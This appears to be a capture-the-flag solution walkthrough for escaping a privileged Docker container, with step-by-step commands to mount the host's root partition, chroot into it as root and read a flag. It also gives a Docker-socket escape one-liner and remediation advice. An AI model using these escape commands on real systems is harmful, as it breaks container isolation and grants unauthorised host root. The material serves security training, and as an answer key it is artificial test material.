# T1611 – Docker Container Escape | Solution Walkthrough
**Difficulty:** Expert | **OS:** Linux | **MITRE:** T1611

## Objective
Escape from a `--privileged` Docker container to the host system and read the
host's root-owned flag file.

## Background: Privileged Container Risk
`--privileged` grants the container ALL Linux capabilities, disables seccomp/AppArmor,
and allows access to all host `/dev` block devices. This effectively gives the
container root access to the host.

## Step 1 – Enter the Challenge Container
```bash
# As player on the host:
~/start_challenge.sh
# You are now inside the container as ctfuser
```

## Step 2 – Verify Privileged Context
```bash
# Inside container:
cat /proc/1/status | grep CapEff
# CapEff: 0000003fffffffff   ← all caps set = privileged!

# Or: check for block devices
ls /dev/sd* /dev/xvd* /dev/nvme* 2>/dev/null
# → /dev/sda  /dev/sda1  /dev/sda2 ...  (host block devices!)
```

## Step 3 – Identify Host Root Filesystem
```bash
# Inside container – list block devices with sizes
fdisk -l 2>/dev/null | grep "^/dev"
# Identify the largest partition (likely host root filesystem)

# Alternative: check /proc/mounts for host partition hints
cat /proc/mounts | head -5
```

## Step 4 – Mount Host Filesystem
```bash
# Inside container:
mkdir /mnt/host
mount /dev/sda1 /mnt/host   # Use the identified host root partition
ls /mnt/host
# bin  boot  etc  home  lib  root  usr  var  ...  (host filesystem!)
```

## Step 5 – Chroot to Host and Capture Flag
```bash
# Inside container:
chroot /mnt/host /bin/bash

# Now you're executing in HOST context as root:
id       # uid=0(root) gid=0(root)
hostname # host's hostname (different from container)
cat /root/.challenge/flag.txt
# HACKTIFY{DOCKER_PRIVILEGED_ESCAPE_<hash>}
```

## Alternative: Docker Socket Escape
If the container has access to the Docker socket (`/var/run/docker.sock`):
```bash
docker run -v /:/host --rm -it ubuntu chroot /host /bin/bash
# Instantly maps host root inside a new container
```

## Key Concepts
| Method | Requirement | Effect |
|---|---|---|
| Block device mount | `--privileged` or `cap_sys_admin` | Full host FS access |
| Docker socket abuse | `/var/run/docker.sock` accessible | Spawn new containers |
| `cap_sys_ptrace` | SYS_PTRACE capability | Inject into host PID 1 |

## Remediation
- Never use `--privileged` in production; use specific `--cap-add` only.
- Use user namespaces: `--userns-remap=default`.
- Block host device access: `--device` whitelist only.
- Secure the Docker socket (never bind-mount it into containers).
